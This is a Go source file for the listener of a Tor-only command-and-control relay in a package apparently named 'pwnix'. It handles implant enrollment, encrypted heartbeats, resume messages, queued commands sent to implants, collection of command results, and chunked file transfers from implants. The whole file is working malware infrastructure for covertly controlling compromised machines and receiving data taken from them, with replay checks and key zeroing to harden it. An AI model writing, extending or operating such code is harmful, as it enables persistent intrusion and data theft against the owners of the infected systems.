package c2relay

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"time"

	"pwnix/internal/implant"
)

// Listener handles enrollment and sealed implant frames for one Tor-only C2
// relay. It performs auth/replay checks before mutating session state.
type Listener struct {
	relay *Relay
}

func NewListener(relay *Relay) (*Listener, error) {
	if relay == nil {
		return nil, ErrInvalidConfig
	}
	return &Listener{relay: relay}, nil
}

func (l *Listener) sealAck(ctx context.Context, sessionID, status string) ([]byte, error) {
	if err := l.relay.RequireTor(ctx); err != nil {
		return nil, err
	}
	seq, err := l.relay.sessions.NextServerSeq(sessionID)
	if err != nil {
		return nil, err
	}
	key, err := l.relay.sessions.SessionKey(sessionID)
	if err != nil {
		return nil, err
	}
	defer zeroBytes(key)
	ack := implant.AckPayload{SessionID: sessionID, Seq: seq, Status: status}
	return implant.SealEnvelope(key, implant.EnvAck, sessionID, seq, l.relay.cfg.MaxMessageBytes, ack)
}

func zeroBytes(b []byte) {
	for i := range b {
		b[i] = 0
	}
}

// Handle processes one bounded request frame. Enrollment requests return an
// enrollment response; sealed envelopes return a sealed Ack envelope.
func (l *Listener) Handle(ctx context.Context, raw []byte) ([]byte, error) {
	if l == nil || l.relay == nil {
		return nil, ErrInvalidConfig
	}
	if err := l.relay.RequireTor(ctx); err != nil {
		return nil, err
	}
	if len(raw) == 0 || len(raw) > l.relay.cfg.MaxMessageBytes {
		return nil, fmt.Errorf("%w: frame size out of range", ErrInvalidConfig)
	}
	// Enrollment request (plain bounded JSON with token/public key).
	if req, err := implant.DecodeEnrollmentRequest(raw); err == nil {
		resp, err := l.relay.Enroll(ctx, req)
		if err != nil {
			return nil, err
		}
		return json.Marshal(resp)
	}
	env, err := implant.DecodeEnvelope(raw, l.relay.cfg.MaxMessageBytes)
	if err != nil {
		return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
	}
	key, err := l.relay.sessions.SessionKey(env.SessionID)
	if err != nil {
		return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
	}
	defer zeroBytes(key)
	opened, plain, err := implant.OpenEnvelope(key, raw, l.relay.cfg.MaxMessageBytes)
	if err != nil {
		return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
	}
	if opened.SessionID != env.SessionID || opened.Seq != env.Seq || opened.Type != env.Type {
		return nil, ErrUnauthorized
	}
	if !l.relay.sessions.AcceptSeq(env.SessionID, env.Seq) {
		return nil, ErrReplay
	}
	meta, err := l.relay.sessions.Get(env.SessionID)
	if err != nil {
		return nil, err
	}
	switch opened.Type {
	case implant.EnvHeartbeat:
		hb, err := implant.DecodeHeartbeat(plain)
		if err != nil {
			return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
		}
		if hb.SessionID != env.SessionID || hb.ImplantID != meta.ImplantID {
			return nil, ErrUnauthorized
		}
		if err := l.relay.sessions.Touch(env.SessionID); err != nil {
			return nil, err
		}
		return l.sealAck(ctx, env.SessionID, "ok")
	case implant.EnvResume:
		payload, err := implant.DecodeResume(plain)
		if err != nil {
			return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
		}
		if payload.SessionID != env.SessionID || payload.ImplantID != meta.ImplantID {
			return nil, ErrUnauthorized
		}
		if _, err := l.relay.sessions.MarkReconnected(env.SessionID); err != nil {
			return nil, err
		}
		return l.sealAck(ctx, env.SessionID, "resumed")
	case implant.EnvResult:
		res, err := implant.DecodeResult(plain)
		if err != nil {
			return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
		}
		if err := l.relay.sessions.CompleteCommand(env.SessionID, res); err != nil {
			return nil, err
		}
		return l.sealAck(ctx, env.SessionID, "result_recorded")
	case implant.EnvChunk:
		chunk, err := implant.DecodeChunk(plain)
		if err != nil {
			return nil, fmt.Errorf("%w: %v", ErrUnauthorized, err)
		}
		complete, _, err := l.relay.sessions.RecordChunk(env.SessionID, chunk)
		if err != nil {
			return nil, err
		}
		status := "chunk_acked"
		if complete {
			status = "transfer_complete"
		}
		return l.sealAck(ctx, env.SessionID, status)
	default:
		return nil, fmt.Errorf("%w: unexpected envelope type %q", ErrUnauthorized, opened.Type)
	}
}

func (l *Listener) EnqueueCommand(ctx context.Context, sessionID string, cmd implant.CommandPayload) error {
	if l == nil || l.relay == nil {
		return ErrInvalidConfig
	}
	return l.relay.dispatcher.Enqueue(ctx, l.relay.gate, sessionID, cmd)
}

// NextCommand pops the next queued command and seals it for the session.
func (l *Listener) NextCommand(ctx context.Context, sessionID string) ([]byte, implant.CommandPayload, error) {
	var zero implant.CommandPayload
	if l == nil || l.relay == nil {
		return nil, zero, ErrInvalidConfig
	}
	cmd, err := l.relay.dispatcher.Next(ctx, l.relay.gate, sessionID)
	if err != nil {
		return nil, zero, err
	}
	key, err := l.relay.sessions.SessionKey(sessionID)
	if err != nil {
		return nil, zero, err
	}
	defer zeroBytes(key)
	seq, err := l.relay.sessions.NextServerSeq(sessionID)
	if err != nil {
		return nil, zero, err
	}
	raw, err := implant.SealEnvelope(key, implant.EnvCommand, sessionID, seq, l.relay.cfg.MaxMessageBytes, cmd)
	if err != nil {
		return nil, zero, err
	}
	return raw, cmd, nil
}

func (l *Listener) Result(ctx context.Context, sessionID, commandID string) (implant.ResultPayload, error) {
	if l == nil || l.relay == nil {
		return implant.ResultPayload{}, ErrInvalidConfig
	}
	return l.relay.dispatcher.Result(ctx, l.relay.gate, sessionID, commandID)
}

func (l *Listener) TransferData(ctx context.Context, sessionID, transferID string) ([]byte, bool, error) {
	if l == nil || l.relay == nil {
		return nil, false, ErrInvalidConfig
	}
	if err := l.relay.RequireTor(ctx); err != nil {
		return nil, false, err
	}
	return l.relay.sessions.TransferData(sessionID, transferID)
}

func (l *Listener) SweepIdle(timeout time.Duration) []string {
	if l == nil || l.relay == nil {
		return nil
	}
	return l.relay.sessions.Sweep(timeout)
}

var _ = errors.New
